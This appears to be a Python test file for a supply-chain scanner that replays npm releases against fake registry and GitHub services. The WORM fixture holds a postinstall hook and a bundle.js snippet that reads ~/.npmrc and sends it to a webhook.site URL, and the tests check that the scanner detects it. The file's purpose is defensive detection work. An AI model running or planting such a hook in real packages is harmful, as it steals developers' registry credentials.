"""End-to-end replays against a fake registry and a fake GitHub."""

import json

from helpers import FakeWeb, package_json

from suplens import report
from suplens.check import check_release

CLEAN = {"package.json": package_json(), "index.js": "module.exports = (s) => s.padStart(2);\n"}

# Shaped like the 2025-2026 npm worms: a new postinstall hook runs a bundled file that is not in
# the repository, reads ~/.npmrc and ships it to a webhook. Inert: these are just strings.
WORM = {
    "package.json": package_json(scripts={"postinstall": "node bundle.js"}),
    "index.js": CLEAN["index.js"],
    "bundle.js": (
        "const t = require('fs').readFileSync(process.env.HOME + '/.npmrc');\n"
        "require('https').request('https://webhook.site/x').end(t);\n"
    ),
}


def _web():
    web = FakeWeb()
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": WORM}, git_heads={"1.0.1": "f00d"})
    web.repo_archive("acme/widget", "v1.0.0", CLEAN)
    # The attacker published from a stolen token: no commit f00d and no v1.0.1 tag upstream.
    return web


def test_replay_worm_release_is_suspicious():
    result = check_release("widget", "1.0.1", fetch=_web())
    rules = {f.rule for f in result.findings}
    assert result.verdict == "suspicious"
    assert {
        "install-script",
        "credential-files",
        "exfiltration-shape",
        "release-commit-missing",
        "no-source-ref",
    } <= rules


def test_worm_detected_against_source_when_tag_exists():
    web = _web()
    web.repo_archive("acme/widget", "v1.0.1", CLEAN)
    result = check_release("widget", "1.0.1", previous="1.0.0", fetch=web)
    rules = {f.rule for f in result.findings if "repository" in f.message or "v1.0.1" in f.message}
    assert {"install-script", "file-not-in-repo"} <= rules


def test_clean_release_is_ok():
    web = FakeWeb()
    v2 = {**CLEAN, "index.js": CLEAN["index.js"] + "// faster\n"}
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": v2})
    web.repo_archive("acme/widget", "v1.0.1", v2)
    result = check_release("widget", "1.0.1", fetch=web)
    assert result.verdict == "ok", result.findings


def test_reports():
    result = check_release("widget", "1.0.1", fetch=_web())
    data = json.loads(report.to_json(result))
    assert data["verdict"] == "suspicious"
    assert data["findings"][0]["severity"] == "high"
    text = report.to_text(result)
    assert text.startswith("widget@1.0.1") and "SUSPICIOUS" in text
